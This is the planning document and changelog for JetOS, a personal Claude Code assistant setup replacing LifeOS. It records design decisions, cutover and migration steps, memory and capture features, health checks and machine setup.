- **D13 · Shareable by design. Decided 2026-12-07.** JetOS is as standalone as possible, so it could be shared with others, and all of the owner's personal data belongs in their dotfiles' data folder. So the repo carries code, generic defaults and tests. The owner's data, their autoMode trusted list and each machine's role live in `~/.config/jetos`, and their dotfiles fill that folder. Going public is a later call; ISC-41 makes it possible.

## Out of scope for 1.0
- Context-window bar, quote line, persona agents, always-on listening devices, a dashboard (unless D5 adds one).

## Next (plan as of 2026-12-06 evening; the owner picks up tomorrow)

Estimated at two more sessions like 2026-12-06, with the cutover in one sitting.
1. **Inbox triage** (ISC-27): done and verified 2026-12-06. The brief run also showed Compass live, offering G0 as its one check-in (ISC-37).
2. **Before cutover** (about 5 to 6 hours):
   - ~~JetOS's one CLAUDE.md, plus the budget and enforcer checks (ISC-1, 2)~~ built 2026-12-06. ISC-1 and ISC-2 are verified.
   - ~~Permission rules (ISC-33)~~ built 2026-12-06, with the owner's picks. It's verified at the cutover install.
   - The "would feel off" leftovers, each decided with the owner (ISC-34).
   - ~~`jetos doctor` (ISC-11, 20, 26, 35)~~ built 2026-12-06. ISC-11 and ISC-35 are verified. ISC-20 and 26 close at the cutover.
   - ~~Dotfiles carrying `~/.config/jetos`~~ linked 2026-12-07. Still to do: the restore drill from GitHub (ISC-14), the ownership lint (ISC-10), and paid-API caps (ISC-18).
   - ~~The installer replaces LifeOS by itself, on any machine (ISC-40)~~ built 2026-12-07 as `bin/jetos migrate`.
   - ~~The repo scrub, so it could be shared (ISC-41, D13), then its lint~~ done 2026-12-07. Before any public release: LifeOS's MIT notice and a fresh-history export.
3. **Cutover** (about 1.5 hours, the owner at the keyboard, in a regular terminal):
   - `bin/jetos migrate --role laptop`, read the plan, then the same with `--apply`. It backs up, rehearses the restore, exports through the phone guard, uninstalls LifeOS and installs JetOS (ISC-19, 21, 33, 40).
   - `claude plugin install` for pstack and jetos. On the mini, `phone_guard --add`, then the same migrate with `--role server`.
   - `jetos doctor` clean (ISC-20).
   - Later, on the work laptop, the owner runs the same with `--role work` themselves.
4. **14 live days** (ISC-22): the built-but-unproven criteria prove out live (ISC-3, 4, 16, 17, 23, 29 to 32). Fix what bites the same day, with a failing test first.

## Changelog
- **2026-12-07** · CLAUDE.md has no word cap of its own (ISC-1). Its test held it to 600 words, a target this ISA never set. Fitting the new bypass rule under it dropped the memory core's name, the note that each rule names its enforcer, and who to ask when a hook blocks. ISC-1's 2,000-word budget already counts CLAUDE.md and is now the only limit on it. The cut wording is restored.
- **2026-12-07** · Memory recall uses meaning as well as keywords (ISC-29): LM Studio's local embedding model on loopback, note vectors cached by their content, a login agent from `jetos install`, and a `memory` check in `jetos doctor`. On 103 real prompts, recall goes from 23 to 29 of 58 and quiet from 30 to 37 of 45. Without LM Studio, keywords decide alone.
- **2026-12-07** · Ready to publish (ISC-41): the hooks whose code came from LifeOS are rewritten clean-room, the repo is under 0BSD, and the README asks readers not to install it.
- **2026-12-07** · LifeOS is out of dotfiles (ISC-43, verified): archived, removed through pull request #9, `_BLOG`'s voice files carried into memory notes, and both checkouts level with main.
- **2026-12-07** · The migrator handles a LifeOS too old to ship its uninstaller (the mini's 7.40.4): it moves what LifeOS's install payload names, backs up memory kept inside it, and gains `--no-export` (ISC-40).
- **2026-12-07** · The laptop's switch-over ran (ISC-40). Three misses fixed: a LifeOS launch agent outside the uninstaller's plan, leftover LifeOS settings keys, and plugin advice that skipped `claude plugin marketplace add`.
- **2026-12-07** · The repo is scrubbed of personal data (ISC-41) and `jetos check personal` is the 9th check. The owner's data lives in their dotfiles at `data/jetos/`, linked into `~/.config/jetos` on their own machines only (ISC-14): memory, compass, inbox, permissions, planning notes, the release gate's and migrator's config, pronunciations and the term list. The release gate is generic, and dotfiles no longer reinstalls LifeOS.
- **2026-12-07** · `bin/jetos migrate` built (ISC-40): it replaces LifeOS on any machine with that machine's own data, by driving LifeOS's own reversible uninstaller. Added a `work` role, which never pushes. JetOS is now shareable by design (D13): autoMode's personal lines moved to `~/.config/jetos/automode.json`, and ISC-41 records what else must leave the repo before it could go public.
- **2026-12-07** · ISC-40 added: the owner runs LifeOS on their work laptop too and expects `jetos install` to replace it there, with that machine's own data. Four gaps recorded: the installer refuses LifeOS today, the autoMode names personal repos as trusted, the memory core is this laptop's own, and no role keeps work data from reaching the repo.
- **2026-12-06** · `jetos doctor` built: a read-only machine check covering config, lifeos, pstack, plugins, tailscale, power and install. ISC-11 is verified. ISC-20, 26 and 35 have their checks built, and they close at the cutover or after a push. Inbox triage was verified on the first real capture (ISC-27).
- **2026-12-06** · People are memory notes (D12, ISC-39 verified). Memory recall now brings back a note when the prompt contains its full multi-word title, like a person's name. The export (ISC-19) moves the people notes and `CONTACTS.md` into JetOS memory, behind a phone-guard pass.
- **2026-12-06** · Compass built, seeded from TELOS and trimmed by the owner (ISC-36 to ISC-38 verified). It has a one-item slot in Ram's brief and a shorthand-logging hook, bringing the total to 15 hooks and 2 skills.
- **2026-12-06** · JetOS's own skills now ship as the local plugin `jetos@jetos`, which `jetos install` enables. `jetos check` gained a 6th check, skills (ISC-5, verified). Fixed tests speaking aloud through the real voice (the double-voice incident, ISC-30).
- **2026-12-06** · Ram ported (ISC-32): engines, greeting hook and a short skill, at 130 of 130 parity with LifeOS. 13 hooks now. A 7th test suite (ram) runs in `jetos check`.
- **2026-12-06** · open-pstack v1.22.0 vendored and pinned (ISC-26), with `bin/jetos pstack vendor|status`. `jetos install` gained a pstack component, which uses a local plugin folder and so never auto-updates. Two things are worth knowing:
  - **Bun:** pstack's `poteto-mode` skill runs on Bun, though JetOS's own code stays Python.
  - **Session-start mandate:** pstack's note tells Claude to route all non-trivial engineering through `poteto-mode`. That is pstack's intended design, and it is how D8's work loop takes effect.

  Measured cost: 2,619 words per session (ISC-1).
- **2026-12-06** · `jetos install` built (ISC-7): user scope (gated behind cutover), project trials, uninstall, dry runs, and a health report covering the phone guard, memory core and gitleaks. The JetOS-project statusline trial now runs through it. `jetos check` gained a sixth test suite (install) and confirms every hook is registered.
- **2026-12-06** · Statusline built from the Card design the owner picked, after a three-way panel (Chips, Dashboard, Card) replaced the rejected Hairline. Weather and location come from a background cache: location by IP, so it shows where the connection appears to be. On for JetOS sessions as a trial.
- **2026-12-06** · Statusline decided (D10, ISC-23 rewritten): two lines, weekly usage with its reset day, the git branch and unpushed commits, everything laid out by a config file the owner owns. "Settings over opinions" is now a JetOS rule for anything the owner sees. The designer is drafting the layout and palette. The ISA validator now accepts criteria that run onto indented lines.
- **2026-12-06** · Reply-format check and memory built (ISC-31, ISC-29). The format check flags instead of blocking, which keeps the owner's 2026-09-21 ruling on LifeOS's FormatGate. Memory: the core loads at session start rather than on every prompt, per-prompt pointers appear only on a strong match, and a 21-prompt eval set the cut-off. The builder drafted a 282-word core from LifeOS's 3,100 words of always-on memory, for the owner to edit. `jetos check` now covers Stop hooks and a fourth test suite (memory).
- **2026-12-06** · Usage inventory done (`~/.config/jetos/planning/2026-12-06-lifeos-usage-inventory.md`, spot-checked by the builder) and D9 decided from it. Added ISC-29 to ISC-35. The mini had been dropping off Tailscale because `pmset` had it sleeping after 1 minute idle. A wake-on-LAN from the edge Pi only gives a dark wake of about 45 seconds before it sleeps again. Since 3:21 pm the mini has `sleep 0` and `autorestart 1`. The edge Pi has no wake watchdog yet (ISC-35).
- **2026-12-06** · `bin/jetos check` built (Python standard library, in `check/`). It validates this ISA, loads every hook on bad input to prove it fails closed, runs all three test suites, runs gitleaks over every commit and the working tree, and confirms the pre-push gate is on. `githooks/pre-push` runs it before every push. ISC-6 verified; ISC-3, 4, 8 and 9 progressed. D8 decided (no Algorithm, all of pstack, budget raised to 4,000 words). Added ISC-27 (inbox triage) and ISC-28 (pstack usage count). The checker's own tests (51) caught 16 of 17 deliberate breaks; the one missed is a zero-tests guard that Python 3.12 and later already enforce.
- **2026-12-06** · Mini set up over SSH on Tailscale. JetOS cloned with a read-only GitHub deploy key. Its own read-only inbox key went in a mode-600 `~/.aws/credentials` file, the owner's choice since the mini's Keychain is locked to SSH sessions. The launchd pull runs from `~/Library/Application Support/JetOS` because macOS blocks background jobs from reading the external drive that holds `~/projects`. ISC-12 verified.
- **2026-12-06** · Capture connector built in `capture/`: Python standard library on Lambda, a fixed bearer token instead of OAuth (claude.ai connectors accept an API key or request header), 25 unit tests, CloudFormation template, and deploy, probe and pull scripts. Deployed the same day to the owner's personal AWS account (stack `jetos-capture`, us-east-1). The live probe passed 10 of 10 and `bin/pull-inbox.sh` pulled the probe note to the laptop. First real phone capture the same day: receipt `cap-20261206-191546-75e44d` from the Claude iPhone app, matched in the server log and pulled to the laptop. The laptop now pulls every 5 minutes with launchd, using a read-only IAM user whose key lives in the Keychain. The live probe passed 13 of 13. ISC-12 stays open until the mini pulls too. The repo is now on GitHub (private, 2026-12-06). The mini still needs a clone and its own key from `bin/make-reader-key.sh`. This laptop can reach the mini over SSH, but its key isn't authorized there.
- **2026-12-06** · D5 decided (Ram, TELOS, People, voice). L3 replaced with the owner's pick: the outcome-focused sentence. All seven decisions are now made.
- **2026-12-06** · D3 (capture connector), D4 (all three vendors), D6 (install a pstack port) and D7 (push only on the owner's word) decided. Added ISC-25 (connector auth) and ISC-26 (pinned pstack port); ISC-8 and ISC-12 reworded to match.
- **2026-12-06** · D1 decided (one `jetos` repo; curated memory in dotfiles). D2 decided (AWS is home for raw data). The owner asked to clarify D3 (capture) and D4 (vendors) before answering.
- **2026-12-06** · Created from the README, three planning notes, and measurements of LifeOS and pstack. Status: draft for the owner's review.
